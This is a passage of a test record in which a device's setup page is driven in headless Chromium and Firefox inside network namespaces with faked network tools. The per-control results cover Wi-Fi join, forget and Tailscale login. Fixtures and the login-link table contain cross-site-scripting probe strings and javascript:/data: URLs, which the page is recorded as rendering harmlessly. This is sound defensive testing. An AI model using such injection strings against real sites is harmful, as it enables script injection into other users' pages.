# The setup page in a real headless browser — first check (plan #537)

**What this is.** `docs/host-audit.md` §4 recorded, as a gap: *"Did not run: any real browser, any external pen-test tool, any run on the hotspot or tailnet path…"* (docs/host-audit.md:233). So far `src/setup.html` had only been read statically and emulated (Node/jsdom, host-audit.md:219; the repository tests in `tests/setup_page.rs` are static string guards). This document records the first time the page was actually driven in real browsers: headless **Chromium** and **Firefox** (Playwright) against the real `tailvision` binary built at tip `b1dd22d`, reached from addresses that `classify()` (`src/web.rs:129`) treats as hotspot/tailnet clients — never loopback — with every external tool (wpa_supplicant, nmcli, tailscale, …) faked. It changes nothing and fixes nothing.

This page is a record of six browser runs (items `env-recipe`, `run-wifi`, `run-flow`, `run-tailscale`, `run-key`, `run-crossorigin` of plan #537) plus a static mapping (`pending-fixes-map`). Where two runs disagree, both records are reported and attributed. Where a run's handoff recorded a fact, it is cited to that run. The raw evidence files (per-run JSON timelines, screenshots, driver sources) were scratch in `$TMPDIR` on the run machine and are gone; **the durable form of every record is this document.** No control needed to be re-run for this document — every control already had a record in the hands of the runs below.

---

## 1. Scope: what ran, and what did **not** run

**Ran (host only):**

- The real binary, built on the host at integration tip `b1dd22d` with `cargo build` (debug; `run-wifi` used `cargo build --release`). No cross build — nothing was compiled for ARM or any target other than the host.
- Real headless Chromium and real headless Firefox (exact versions per run in §2.1), driving every control of the setup page: the Wi-Fi list, Rescan, Join with a PSK, Forget, Go online, Cancel, the Tailscale auth-key form, the login button and login link, and key generation and display (plus the Rename control and the state polling / error states).
- A server started with `--no-hotspot` and a temporary `--state-dir` (exact commands in §2.2–2.3), reached from a **separate network namespace** at a `10.42.0.x` (x≠1) source address, which `classify()` treats as `Client::Hotspot`. Loopback was measured, not used as a client: loopback and `10.42.0.1` both get **403** on `/` and `/api/state` (§2.2).
- Fake `wpa_supplicant`, `wpa_cli`, `nmcli`, `tailscale`, `hostapd`, `dnsmasq` and friends first on the server's `PATH` (§2.2), with an argv audit log, so no real network state changed. Before/after diffs of `ip addr; ip route; iptables-save; nft list ruleset; ls /sys/class/net` were empty except a DHCP lease clock (§2.2, env-recipe).
- Cross-origin attacks from a page on another local port / address (§4), including Local-Network-Access checks and emulated DNS rebinding, against every setup POST.

**Did not run (out of scope here):**

- **No board, no device.** Nothing from this plan touched hardware; the board checks of tip `b1dd22d` are plans #506/#509.
- **No real hotspot**, no real access point, no real `wpa_supplicant`, no real `NetworkManager`/`nmcli`, no real `tailscale` daemon or login account; **no contact with login.tailscale.com or anything outside the test namespaces** — login links were inspected in the DOM and never clicked.
- **No cross build** ("build the host binary" only), no video recording (#495), no tailvision-02 screens (#472), no MCP-over-TLS or firmware checks.
- **No #491 or #536 branch was built or run.** Everything was measured at tip `b1dd22d`, where none of those changes are applied. The findings expected to be closed by them are named in §6 and not re-reported as new.
- Clickjacking against `join`/`forget`/`hostname`/`tailscale/key` was only shown *possible* by framing `/`, not driven (those endpoints refuse non-JSON bodies anyway, §4).
- No external pen-test tool, no fuzzing of the MCP endpoint (still un-ran, as host-audit.md recorded).

**Nothing was fixed and no existing file was changed.** Every item of the plan left the repository clean at `b1dd22d`; this document is the only file the plan adds.

---

## 2. Environment — the exact commands

All runs used the same pool machine: **Ubuntu 24.04.5 LTS (x86_64, user `orion`), kernel 6.8.0-147-generic, rustc/cargo 1.100.1, Python 3.12.3, `sudo -n` (NOPASSWD)**. `run-wifi` and `run-tailscale` additionally ran Node v22 (installed to `$CONNECTED_DEPS_DIR/node`); the other runs used the pip route because the image has no Node.

### 2.1 Browser / Playwright versions per run

The runs did not all use the same browsers. Versions below are what each run reported (`browser.version()` / UA).

| run (item) | Playwright | Chromium | Firefox | notes |
|---|---|---|---|---|
| env-recipe | 1.66.0 (pip venv) | **160.0.8195.19** | **162.0** | builds chromium-1259 / firefox-1586 |
| run-flow | 1.66.0 (Python) | **160.0.8195.19** (`HeadlessChrome/160.0.8195.19` UA) | **162.0** (`Firefox/162.0` UA) | launched `--no-sandbox --disable-dev-shm-usage` |
| run-wifi | 1.66.1 (Node v22.21.0) | **161.0.8219.4** (full build, `channel:'chromium'`) | **162.0.1** | system libs via `npx playwright install-deps chromium firefox` |
| run-tailscale | 1.66.1 (Node 22.12.0) | **161.0.8219.4** (chromium-1260) | **162.0.1** (firefox-1589) | Node + browsers installed fresh into `$CONNECTED_DEPS_DIR` |
| run-key | 1.66.0 (Python) | **160.0.8195.19** (chrome-headless-shell-1259, `--no-sandbox`) | **162.0** | |
| run-crossorigin | 1.66.0 (Python) | **160.0.8195.19** (chromium-1259, `channel='chromium'`) | **162.0** (firefox-1586) | |
| pending-fixes-map | no run — static reading of the #491/#536 refs | — | — | |

Behavior was identical across the two Chromium builds (160 vs 161) and the two Firefox builds (162.0 vs 162.0.1) everywhere a control was measured in both, **except** the hostname-`pattern` console noise (§3.13-1) and the favicon request (§3.13-2), which are reported as run-vs-run disagreements.

### 2.2 Canonical recipe (item `env-recipe`)

Playwright and both browsers into `$CONNECTED_DEPS_DIR`, with the 17 system libraries the image lacks:

```bash
mkdir -p "$CONNECTED_DEPS_DIR/playwright" && cd "$CONNECTED_DEPS_DIR/playwright" \
  && python3 -m venv venv && ./venv/bin/pip install --quiet playwright
PLAYWRIGHT_BROWSERS_PATH="$CONNECTED_DEPS_DIR/playwright/browsers" \
  ./venv/bin/playwright install chromium firefox

sudo -n apt-get install -y libxcomposite1 libxdamage1 libxfixes3 libxrandr2 libasound2t64 \
  libatk1.0-0t64 libatk-bridge2.0-0t64 libatspi2.0-0t64 libgbm1 \
  libxcb-shm0 libxcursor1 libgtk-3-0t64 libpangocairo-1.0-0 libpango-1.0-0 \
  libcairo-gobject2 libcairo2 libgdk-pixbuf-2.0-0
```

Build (host, no cross-build):

```bash
cd /home/orion/connected-work/task && cargo build     # → target/debug/tailvision "tailvision 0.1.0"
```

**Namespaces.** Loopback is not usable as a client: `classify()` (`src/web.rs:129`) maps loopback and the hotspot's own address (`on_hotspot`, `src/web.rs:82`) to `Client::Other`, and `require_key` (`src/web.rs:38`) answers **403** on `/` and `/api/state` for `Other`. And inside a *single* namespace a connection to a local address presents that address as its source, so one namespace is not enough — the browser must live in a second one. `unshare -rn` is blocked by AppArmor on this image (`/proc/self/uid_map: Operation not permitted` while `kernel.apparmor_restrict_unprivileged_userns=1`), so the canonical route is `sudo -n ip netns`, two namespaces joined by a veth pair (`$TMPDIR/tv-env/net-setup.sh`):

```bash
#!/bin/bash
set -eu
sudo -n ip netns add tvdevice 2>/dev/null || true
sudo -n ip netns add tvclient 2>/dev/null || true
sudo -n ip link del dev0 2>/dev/null || true
sudo -n ip link add dev0 netns tvdevice type veth peer name dev1 netns tvclient
sudo -n ip netns exec tvdevice sh -c 'ip link set lo up; ip addr add 10.42.0.1/24 dev dev0; ip link set dev0 up'
sudo -n ip netns exec tvclient sh -c 'ip link set lo up; ip link set dev1 name eth0; ip addr add 10.42.0.2/24 dev eth0; ip link set eth0 up; ip route add default dev eth0'
ip netns exec tvdevice ip -4 addr show dev dev0 | grep -q 10.42.0.1
ip netns exec tvclient ip -4 addr show dev eth0 | grep -q 10.42.0.2
echo "netns tvdevice (10.42.0.1) and tvclient (10.42.0.2) are up"
```

`10.42.0.2` (x≠1) classifies as **Hotspot**. Proof, executed by `env-recipe` (`proof.sh`):

```text
== tvclient (peer 10.42.0.2)      GET / -> 200 ; GET /api/state -> client = "hotspot", hostname = tvtest,
                                     wifi = connected/10.42.0.1/hotspot, scan = the 5 fake SSIDs, saved = ["OldHome"]
== tvdevice (peer 10.42.0.1)      GET / -> 403
== tvdevice loopback (127.0.0.1)  GET / -> 403
```

**Server start** (`$TMPDIR/tv-env/server.sh`) — note `--no-hotspot`, the temporary `--state-dir`, `setpriv` dropping to uid 1000 so the server never runs as root, and fakes first on `PATH`:

```bash
#!/bin/bash
set -eu
TV_ENV="$(cd "$(dirname "$0")" && pwd)"
REPO="${REPO:-/home/orion/connected-work/task}"
STATE_DIR="$(mktemp -d "${TMPDIR:?set TMPDIR}/tv-statedir.XXXXXX")"
export TV_STATE="$TV_ENV/state" TV_FAKE_LOG="$TV_ENV/state/argv.log"
echo "state-dir: $STATE_DIR"
exec sudo ip netns exec tvdevice \
  env -i "HOME=$HOME" "USER=$(id -un)" "TV_STATE=$TV_STATE" "TV_FAKE_LOG=$TV_FAKE_LOG" \
      "PATH=$TV_ENV/fakes:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin" "RUST_LOG=info" \
  /usr/bin/setpriv --reuid="$(id -u)" --regid="$(id -g)" --clear-groups \
  "$REPO/target/debug/tailvision" --no-hotspot --no-gadget --no-led \
    --camera uvc --device /nonexistent/video0 --bind 0.0.0.0:8080 \
    --state-dir "$STATE_DIR" --status-file ""
```

**Fake tools.** The server can call `nmcli`, `busctl`, `hostname`, `hostnamectl`, `raspi-config`, `iw`, `rfkill` (NetworkManager path — taken because the fake `nmcli` is on `PATH`), `tailscale` (`status --json`, `whois --json IP`, `up --auth-key`, `up --reset --ssh --json`, `logout`, `set --hostname`); the wpa-path programs (`wpa_cli`, `wpa_supplicant`, `udhcpc`, `hostapd`, `dnsmasq`, …) are stubbed but never reached in the canonical setup. Fakes read state files from `state/` and append every argv to `state/argv.log`. Representative pair, verbatim:

```bash
#!/bin/bash                                   # fakes/nmcli
TV_STATE="${TV_STATE:-$(cd "$(dirname "$0")/.." && pwd)/state}"
echo "nmcli $*" >> "${TV_FAKE_LOG:-$TV_STATE/argv.log}"
args="$*"
fail() { echo "simulation: $1" >&2; exit 2; }
case "$args" in
  *"dev status"*)   [ -f "$TV_STATE/fail-dev-status" ] && fail "dev status failed"; cat "$TV_STATE/nmcli-dev-status" 2>/dev/null; exit 0;;
  *"dev show"*)     [ -f "$TV_STATE/fail-dev-show" ] && fail "dev show failed";  cat "$TV_STATE/nmcli-ip4" 2>/dev/null;    exit 0;;
  *"dev wifi list"*)[ -f "$TV_STATE/fail-wifi-list" ] && fail "scan failed";     cat "$TV_STATE/nmcli-wifi-list" 2>/dev/null; exit 0;;
  *"con show"*)     cat "$TV_STATE/nmcli-con-show" 2>/dev/null; exit 0;;
  *"con delete"*)   [ -f "$TV_STATE/fail-con-delete" ] && fail "connection delete failed"; exit 0;;
  *"con add"*)      [ -f "$TV_STATE/fail-con-add" ] && fail "connection add failed"; exit 0;;
  *"con up"*)       [ -f "$TV_STATE/fail-con-up" ] && fail "connection activate failed"; exit 0;;
  *"con down"*)     [ -f "$TV_STATE/fail-con-down" ] && fail "connection deactivate failed"; exit 0;;
  *"radio"*)        exit 0;;
esac
exit 0
```

```bash
#!/bin/bash                                   # fakes/tailscale
TV_STATE="${TV_STATE:-$(cd "$(dirname "$0")/.." && pwd)/state}"
echo "tailscale $*" >> "${TV_FAKE_LOG:-$TV_STATE/argv.log}"
case "$*" in
  "status --json")
    cat "$TV_STATE/ts-status" 2>/dev/null || echo '{"Version":"1.82.0","BackendState":"NeedsLogin","Self":{"HostName":"tvtest","TailscaleIPs":null}}'
    exit 0;;
  "whois --json "*)
    cat "$TV_STATE/ts-whois" 2>/dev/null || echo '{}'
    exit 0;;
  "up --reset --ssh --json")
    if [ -f "$TV_STATE/fail-ts-login" ]; then echo "login error: simulation" >&2; exit 1; fi
    url=$(cat "$TV_STATE/ts-auth-url" 2>/dev/null || echo "https://login.tailscale.com/a/fakelogin123")
    printf '{"Version":"1.82.0","AuthURL":"%s","BackendState":"NeedsLogin"}\n' "$url"
    trap 'exit 0' TERM INT PIPE
    sleep "${TV_TS_LOGIN_SLEEP:-3600}"
    exit 0;;
  "up --reset --ssh --timeout "*"|"up --reset --ssh --auth-key "*)
    if [ -f "$TV_STATE/fail-ts-up" ]; then echo "up failed: simulation" >&2; exit 1; fi
    sleep 0.2; exit 0;;
  "logout") exit 0;;
  "set --hostname "*) exit 0;;
esac
exit 0
```

`fakes/hostname` cats `state/current-hostname` (default `tvtest`); `fakes/hostnamectl set-hostname` writes it (unless `fail-hostnamectl`); `busctl` exits 1 with an error so `pin_psk_only` warns once instead of retrying; `rfkill`/`iw`/`raspi-config` log and exit 0. State knobs: scan lists, saved connections, tailscale status/auth-url/whois, hostname, and `fail-*` switches (`fail-wifi-list`, `fail-con-up`, `fail-con-delete`, `fail-con-add`, `fail-dev-status`, `fail-hostnamectl`, `fail-ts-up`, `fail-ts-login`).

Scan fixtures included SSIDs `<script>alert(1)</script>`, `Tom & Jerry <b>"x"</b>`, an escaped-colon `it:s a trap`, `café ☕ 📸 emoji-ssid`, a 32-byte all-`A` SSID, and a hidden (empty) SSID that `netmgr::scan` drops.

Teardown (`net-teardown.sh`) deletes the veth and both netns and kills the server and fakes (`pkill -x tailvision` — note: kills any tailvision on the machine). Host network state and the repository were verified unchanged; netns/veth fully removed.

**Expected, non-fatal warnings in the server log — not page faults** (all runs):

- `WARN netmgr: local DNS config error=No such file or directory (os error 2) … /etc/NetworkManager/dnsmasq-shared.d/tailvision.conf` at startup and on every hostname change — the only un-fakeable absolute-path write; as non-root it warns and carries on.
- `WARN hotspot: wpa_supplicant interface not found; cannot pin key_mgmt` when the supervisor restarts the "leftover hotspot" on its first 10 s tick.
- The supervisor tick is 10 s: `scan_cache` is warm after startup without pressing Rescan.

### 2.3 Per-run deviations from the canonical recipe (their exact commands)

Every run reached a hotspot-classified client address; the mechanics differ. All used `--no-hotspot --no-gadget --no-led --status-file ""` and a temporary `--state-dir` (or `/dev/null`-style overrides), and fakes first on `PATH`.

**run-wifi** — two *root* netns via `sudo unshare -n`-style root namespaces (`unshare -rn` blocked by AppArmor, as above), server ns `10.42.0.1/24`, browser ns `10.42.0.5/24`; release build:

```bash
cargo build --release   # target/release/tailvision 0.1.0
# server: tailvision --bind 10.42.0.1:8080 --device /nonexistent/video-for-test \
#         --state-dir <tmp>/state-dir --camera uvc --no-hotspot --no-gadget --no-led --status-file ""
cd task.tmp/wifi-check && sudo bash one-run.sh chromium    # or firefox
```

**run-flow** — relaxed the AppArmor gate instead (`sudo -n sysctl kernel.apparmor_restrict_unprivileged_userns=0`, **restored to 1 afterwards**), then a fully unprivileged `unshare -Ur` user-ns suite; two netns keepers (`veth-srv`/`veth-cli`), client `10.42.0.2`, plus a second source `10.42.1.2` for the 403 phase:

```bash
cargo build    # debug
timeout -k 10 3300 unshare -Ur bash "$RF/scripts/controller.sh"
# server: nsenter --net=… env PATH="$RF/bin:…" tailvision \
#   --bind 10.42.0.1:8080 --no-hotspot --no-gadget --no-led --camera uvc \
#   --device /dev/video0 --status-file "" --state-dir "$RF/state/tv"
```

**run-tailscale** — `sudo sysctl -w kernel.apparmor_restrict_unprivileged_userns=0`, Node 22.12.0 fetched into `$CONNECTED_DEPS_DIR/node`, `npm install playwright@latest` (1.66.1), `npx playwright install --with-deps chromium firefox`. Inside `unshare -Urn`, `ip netns` is unusable (`/run` not writable), so the client netns is a bare `unshare -n sleep 3600` + `ip link set veth1 netns $PID` + `nsenter`, client at `10.42.0.23`; `/tmp` is `noexec` here, so the harness lived in `/home/orion/tsrun`:

```bash
cargo build   # debug
unshare -Urn bash /home/orion/tsrun/run-all.sh
# server: tailvision --no-hotspot --no-gadget --no-led --status-file "" \
#   --state-dir /home/orion/tsrun/state --bind 10.42.0.1:8080 --device /nonexistent/video-for-test
```

Sanity: `GET /api/state` from `10.42.0.23` → `"client":"hotspot"`; from the server's own address `10.42.0.1` → **403** (classify excludes `.1`). The fake `nmcli` reports `wlan0:wifi:connected:TestNet` so `any_online()` is true (otherwise `POST /api/tailscale/key` only stores a pending key and never calls `tailscale up`).

**run-key** — did **not** touch the AppArmor sysctl; `sudo -n ip netns` + `setpriv --reuid=1000` for both server and browsers, one listener serving three source classes:

```bash
CARGO_TARGET_DIR=$TMPDIR/cargo-target cargo build --bin tailvision
S=tailvision-runkey
sudo -n ip netns add $S-srv; sudo -n ip netns add $S-cli
sudo -n ip link add veth-srv type veth peer name veth-cli
sudo -n ip link set veth-srv netns $S-srv; sudo -n ip link set veth-cli netns $S-cli
sudo -n ip netns exec $S-srv ip addr add 10.42.0.1/24 dev veth-srv   # + lo: 100.64.0.9/32, 192.168.77.1/24
sudo -n ip netns exec $S-cli ip addr add 10.42.0.7/24 dev veth-cli   # + lo: 100.64.0.7/32, 172.16.5.7/32
# routes so the same browser can also arrive as a tailnet peer (100.64.0.7) or as "other" (172.16.5.7)

sudo -n ip netns exec $S-srv /usr/bin/setpriv --reuid=1000 --regid=1000 --clear-groups \
  env HOME=$TMPDIR/runkey/home PATH="$TMPDIR/runkey/fakebin:/usr/local/bin:/usr/bin:/bin" \
      FAKE_LOG=$TMPDIR/runkey/logs/fake.log RUST_LOG=info \
      $TMPDIR/cargo-target/debug/tailvision \
      --bind 0.0.0.0:8099 --no-hotspot --no-gadget --no-led --camera uvc \
      --state-dir $TMPDIR/runkey/state --status-file /dev/null \
      --wifi-country-file /dev/null --hotspot-password-file /dev/null \
      --usb-ethernet-file /dev/null --usb-console-file /dev/null
```

Classification proof: `http://10.42.0.1:8099/` → 200 `"client":"hotspot"`; `http://100.64.0.9:8099/` (source `100.64.0.7`, fake `tailscale whois` answers a `Node`) → 200 `"client":"tailnet"`; `http://192.168.77.1:8099/` → 403; loopback and `10.42.0.1`-source → 403.

**run-crossorigin** — canonical `sudo -n ip netns` (`tvdev`/`tvcli`), attacker origins `10.42.0.1:8081` (same host, other port), `10.42.0.3:8000` (other address) and `203.0.113.5:8000` (public-looking, for the Local Network Access check); server-side truth captured with `tcpdump -i veth-d 'tcp port 8080' -w srv.pcap`:

```bash
ip netns add tvdev; ip netns add tvcli
ip link add veth-d type veth peer name veth-c
ip link set veth-d netns tvdev; ip link set veth-c netns tvcli
ip -n tvdev addr add 10.42.0.1/24 dev veth-d
ip -n tvcli addr add 10.42.0.2/24 dev veth-c     # browser = hotspot client
ip -n tvcli addr add 10.42.0.3/24 dev veth-c     # attacker, other address
ip -n tvcli addr add 203.0.113.5/32 dev veth-c   # attacker, "public" origin
# server: … tailvision --bind 10.42.0.1:8080 --device /nonexistent/video-for-test --camera uvc \
#         --state-dir $X/state-dir --no-hotspot --no-gadget --no-led --status-file ""
```

The fake tool there is one `_shim` script symlinked as nmcli/tailscale/wpa_cli/…/ip that logs argv and only answers `dev status` and `tailscale status --json`.

### 2.4 The browser drivers

Each run drove the page with a Playwright script that recorded, for every browser: every request (method, URL, content-type, body, selected headers), every response (status, headers, body), `requestfailed`, console messages and `pageerror`, plus DOM snapshots and full-page screenshots per scenario (`run-wifi`: 33 screenshots/browser + ~330 KB JSON records; `run-flow`: 22 screenshots/browser, 781-line driver; `run-tailscale`: 34 screenshots; `run-key`: per-browser `events.json`). The driver sources were ephemeral (`$TMPDIR/{wifi-check,run-flow,tsrun,runkey,xo}`, all now gone); their records live in §3–§4. Two driver-side lessons recorded: toast capture needs a baseline before the click (a re-shown identical toast produces no DOM mutation), and `nmcli -t` output must be colon-joined or every AP is silently dropped by the `<3`-field filter in `split_terse`.

One cross-run generalization, used below: **every POST the page's own `act()` helper sent was recorded with `content-type: application/json` and a JSON body — `{}` for the body-less actions** (stated verbatim by run-tailscale from its full capture; run-key's key/generate capture and run-flow's go-online/cancel captures agree). Where a run's bullet did not restate the request line (e.g. Rescan), the request was this same same-origin JSON POST.

The cross-origin attacker pages (not part of the page under test) are quoted in full in §4.

---

## 3. Per-control records, per browser

Conventions: `→` shows the recorded status and body. "C:" = Chromium, "F:" = Firefox. The page polls `GET /api/state` every 3 s (`fetch … {cache:'no-store'}`) and re-refreshes after every POST (`act()`'s `finally`), so tiles/toasts update without reload. Records below are identical in both browsers unless a browser is named.

### 3.1 Wi-Fi list (network list on load)

*Run: `run-wifi` (C 161.0.8219.4 / F 162.0.1) — "both browsers byte-identical behavior"; corroborated by `env-recipe` smoke, `run-flow` (C 160 / F 162) and `run-key` (C 160 / F 162) load records.*

- **C:** `GET /` → 200 `text/html; charset=utf-8` (13882 B). `#networks` select contains only the placeholder `-- type the name below --` until the first poll lands; `saved` empty; `#psk` and `#authkey` carry `autocomplete="new-password"`, `#ssid_manual` carries `autocomplete="off"`. After the supervisor's first tick warmed `scan_cache`, the select listed the fake scan as **plain text** — option text/value round-trip exact for `<script>alert(1)</script>`, `<img …onerror>`, quotes/backtick/`${1+1}`/`&amp;`/`Colon:AP`, `Café-München-Ω-ß`, `📶 Réseau 5G 🏠`, a 32-byte SSID, a **96-char over-long SSID (rendered fully)**, and a trailing-space padding; the hidden (empty) SSID line and raw `<3`-field garbage lines are dropped by the server. **0 injected alert executions, 0 injected `<script>` tags (the page's own 1 excluded), 0 injected `<img>` nodes.** Console: a verbose password-form hint only (see §3.13 for favicon).
- **F:** identical list rendering and escaping (0 injected nodes). Console on load: the two insecure-password-field warnings plus the hostname-`pattern` error (finding BC-1) — no behavioral difference in the list.
- **Empty list:** with the scan fixture emptied: `200 found 0 networks`, select left at the placeholder.
- `run-flow` load record (C and F): title/h1 `tailvision on browserflow-test`; tiles wifi `disconnected`, tailscale `Stopped`, camera `UVC webcam /dev/video0`, gadget `off …`, key `set`; `#conn`/`#neterr` hidden. (Snapshot artifact noted: chromium's option capture ran before the first poll landed.)

### 3.2 Rescan button

*Run: `run-wifi` (C 161 / F 162.0.1), identical in both.*

- **C:** `POST /api/wifi/rescan` (same-origin JSON POST, `{}` body, `application/json`). Empty scan → `200` toast `found 0 networks`. Failing tool (`fail-wifi-list`) → **400** `scan failed: nmcli -t failed: Error: Scan failed.` with the toast styled `var(--errline)`. A 4 s slow scan kept the button `disabled` while pending, toast after. Rich scan → `found 10 networks`. Console logged one `400` resource error per fault scenario.
- **F:** byte-identical: same statuses, same toast text/styling, same disabled-while-pending; Firefox logs no `400` resource error (its quieter 4xx console is recorded as an asymmetry in BC-14/§3.13-5).
- `run-crossorigin` corroborates the server side: a cross-origin rescan fires `nmcli … dev wifi list ifname wlan0 --rescan yes` (§4).

### 3.3 Join with a PSK

*Run: `run-wifi` (C 161 / F 162.0.1), identical; `run-flow` used join as setup (same shapes on C 160 / F 162).*

- **C:** `POST /api/wifi/join`, `content-type: application/json`, body `{"ssid":"<script>alert(1)</script>","psk":"S3cr3t-PSK-value-one"}` → `200` `joining "…"`. **`#psk` cleared immediately after the HTTP 200** (`src/setup.html:228`). Mid round-trip the wifi tile read `connected to <script>alert(1)</script>, 10.0.0.7` as plain text — no injection. The provisioning box appeared **~17.0–17.2 s** later: `Wi-Fi "…" works (10.0.0.7). Internet access: no.` plus **Go online / Cancel** buttons.
  - Failing activation: box `Join failed. joining "FAILAP" failed: nmcli con failed: …Secret was not provided (fake). Check the password…`; the fake log proves the server then ran `con delete id FAILAP` (auto-forget).
  - Aborted request (route abort): toast `request failed: Failed to fetch`, **PSK kept in the field** (retry-friendly).
  - Empty SSID + empty manual name: toast `pick a network or type its name`, **no request sent**.
- **F:** same requests/responses/rendering. Aborted-request toast text differs only in the browser's fetch wording (see run-flow record under 3.11: `request failed: NetworkError when attempting to fetch resource.`).
- **PSK hygiene (all 3 test PSKs, both browsers):** 0 mentions in any URL, 0 in console/`pageerror`, 0 in DOM snapshots; exactly **1 request body per PSK** — the join POST itself. (But see BC-2: the PSK crossed `exec` in argv.)
- `run-flow` join (both browsers): `{"ssid":"Cafe Guest","psk":"hunter2hunter2"}` → `200 joining "Cafe Guest"; the hotspot goes away for about a minute…`; server log `joined network … back to the hotspot to report internet=false`, `setup hotspot up ssid="browserflow-test-setup"`.

### 3.4 Forget

*Run: `run-wifi` (C 161 / F 162.0.1), identical.*

- **C:** `POST /api/wifi/forget`, `application/json`, body `{"ssid":"<script>alert(1)</script>"}` → `200 forgot "<script>alert(1)</script>"`; fake `con show` state updated; no injection anywhere in the re-render. Failing tool → `400` `nmcli con failed: Error: not authorized / in use (fake).` with error-styled toast.
- **F:** identical statuses, bodies, rendering.

### 3.5 Go online

*Run: `run-flow` (C 160.0.8195.19 / F 162.0), after a join whose provisioning box had appeared; corroborated by `run-crossorigin` §4.*

- **C:** with the fake Tailscale flipped to Running, click **Go online** → `POST /api/go-online`, body `{}`, `content-type: application/json` (+`referer`); → `200 {"ok":true,"message":"going online; the hotspot goes away now"}` (63 B, ~0.4 s). Toast identical text. Provisioning box hidden **2.23 s** later; server log `online and on the tailnet; provisioning complete`; tile `Running as browserflow-test.tailnet-1234.ts.net`.
- **F:** same POST (headers additionally carried `origin` + `accept` — recorded-header-subset nuance in §3.13-4), same `200`, box hidden **2.03 s** later, same tile.
- Both: without a provisioning result, `POST /api/go-online {}` → **400** `nothing to go online with; join a network first` (no button exists in that state).
- `run-flow` observation (not a fault): joining while Tailscale is **already Running** takes `supervisor::join`'s `stay_online` branch — the box reads `Wi-Fi "Cafe Guest" works and the unit is already on Tailscale, so it stays on that network.` with **no** Go online/Cancel buttons.
- Note the provisioning-note delay differs by environment: run-wifi measured ~17 s, run-flow ~25.3 s (its srv netns has no route/DNS so `internet_reachable` fails at the fixture's pace). Reported as both, §3.13-3.

### 3.6 Cancel

*Run: `run-flow` (C 160 / F 162).*

- **C:** re-joined (box after 23.88 s), clicked **Cancel** → `POST /api/cancel`, body `{}`, `content-type: application/json` → `200 {"ok":true,"message":"cancelled"}` (33 B). Toast `cancelled`; box already hidden at the +0.4 s check (`act()` refreshes in `finally`); `#conn` stayed hidden.
- **F:** identical; box after 24.06 s; same 200/toast/hidden sequence.
- Both: `POST /api/cancel` without provisioning → **200** `cancelled` (always succeeds).

### 3.7 Tailscale auth key

*Run: `run-tailscale` (C 161.0.8219.4 / F 162.0.1), "identical results in Chromium and Firefox unless noted". 35× `GET /api/state` (200) per run; all POSTs `application/json` (even `{}`). Context from that item: the fake `nmcli` reports `wlan0:wifi:connected:TestNet` so `any_online()` is true; otherwise `POST /api/tailscale/key` only stores a pending key and never calls `tailscale up`.*

- **C:** `#authkey` attributes: `type="password"` (computed `password`), `autocomplete="new-password"`, `placeholder="tskey-auth-…"`, no `name`, in `form#f-ts-key`.
  - Empty submit → `POST /api/tailscale/key` body `{"authkey":""}` → **400** `{"ok":false,"message":"auth key is empty"}`; toast `auth key is empty`; field stays empty; one browser-generated `400` console line.
  - Failure (fake `tailscale up --reset --ssh --timeout 90s --auth-key …` exits 1): body `{"authkey":"tskey-auth-SECRETTOKEN-DoNotLeak-9f3a2b"}` → **400** `tailscale up failed: auth key invalid or expired (fake tailscale)`; toast shows it; **`#authkey` value kept**; button re-enabled.
  - Success → **200** `joined the tailnet`; toast same; **`#authkey` cleared to `""`**.
  - Leakage: the secret appears in **no** DOM `outerHTML`, **no** page URL, **no** console message, **no** toast — in either browser. (It is in the request body by design; and the fake received it as a `tailscale` argv — BC-2.)
- **F:** all of the above identical, incl. clear-on-success and keep-on-failure; Firefox logs the 400s not at all, plus the usual insecure-password warnings (BC-14).

### 3.8 Tailscale login button and the login link (https-only)

*Run: `run-tailscale` (C 161 / F 162.0.1). Every login-URL scheme tried in both browsers; links inspected in the DOM, **never clicked**.*

`POST /api/tailscale/login` → `200 {"ok":true,"message":"login link ready"}` (link appears ~2 s after the POST per the env-recipe timing note). Each scheme: the fake `tailscale up --reset --ssh --json` printed one JSON line with that `AuthURL`:

| AuthURL tried | Result (both C and F) |
|---|---|
| `https://login.tailscale.com/a/abcdef0123456789` | **clickable `<a>`**, `href` = the URL, `target="_blank"`, `rel="noopener"`, text = URL |
| `http://login.tailscale.com/a/abcdef0123456789` | **not a link** — muted span `(the login link is not an https: URL, so it is not shown)` (`authLink()`, src/setup.html:119-122) |
| `javascript:alert(1)` | **not a link** — same muted span; no dialog fired (dialogs were trapped anyway) |
| `data:text/html;base64,…` | **not a link** — same muted span |
| `//evil.example.com/a` | **not a link** — resolves against the page origin to `http:`, rejected by the same check |
| `https://login.tailscale.com/a/"onmouseover="alert(1)` | clickable `<a>`; `href` percent-encoded (`%22onmouseover=%22alert(1)`); **no event-handler attribute injected**; text node only |
| `https://login.tailscale.com/a/<img src=x onerror=alert(1)>` | clickable `<a>`; `href`/text percent-encoded (`%3Cimg%20src=x…%3E`); **no element injected** |

**https-only is enforced in both browsers for every scheme tried**, on both render paths (the login-button box and `tailscale status`' `AuthURL` in `#ts`).

- **Waiting state** (fake emits no URL, keeps running): `200 {"ok":true,"message":"login started; the link appears here in a moment"}`; `#ts` shows `Waiting for Tailscale to produce a login link…`.
- **Failure** (fake exits 1 with stderr): `200` with the *same* "login started…" message — finding **BC-3**; `#ts` then shows `Login failed: Error: Tailscale control plane unreachable (fake tailscale)` in an err box after the next poll.
- C: no page errors, no dialogs; 3 `Failed to load resource … 400` lines total (one per deliberate 400). F: no page errors; the login controls themselves logged nothing (the load-time `pattern`/password noise is BC-1/BC-14).

### 3.9 Key generation and display

*Run: `run-key` (C 160.0.8195.19 / F 162.0), "identical behaviour in both browsers except where noted". The page never types a secret here, so no secret-field autocomplete applies.*

- **C:** load: `#st-key` = `set`; `#key` renders two `<pre>` blocks, the second embedding `--header "Authorization: Bearer <48-hex key>"`; `#key` contains **0 buttons and 0 inputs**. Two-step button: first click → text `Click again to replace the key`, `data-armed="1"`, not disabled, **no request**; after 5.6 s the label silently reverted (finding BC-5). Generate (second click) — exactly one request:
  `POST /api/key/generate`, `content-type: application/json`, body `{}` (content-length 2), `origin: http://10.42.0.1:8099`, `referer: http://10.42.0.1:8099/` → `200 {"ok":true,"message":"new key set; the browser will ask for it now"}`; toast same, auto-hides after 4 s; key changed (`3f199e70…d1f4` → `58d16b6c…1eeb`). **The key is not in the POST response** (`src/web.rs:470`): the page picks it up from the next `GET /api/state` (`src/web.rs:296`), whose every poll carries `"key":"<48 hex>"` (finding BC-9; the wire half is #491 F2 — §6).
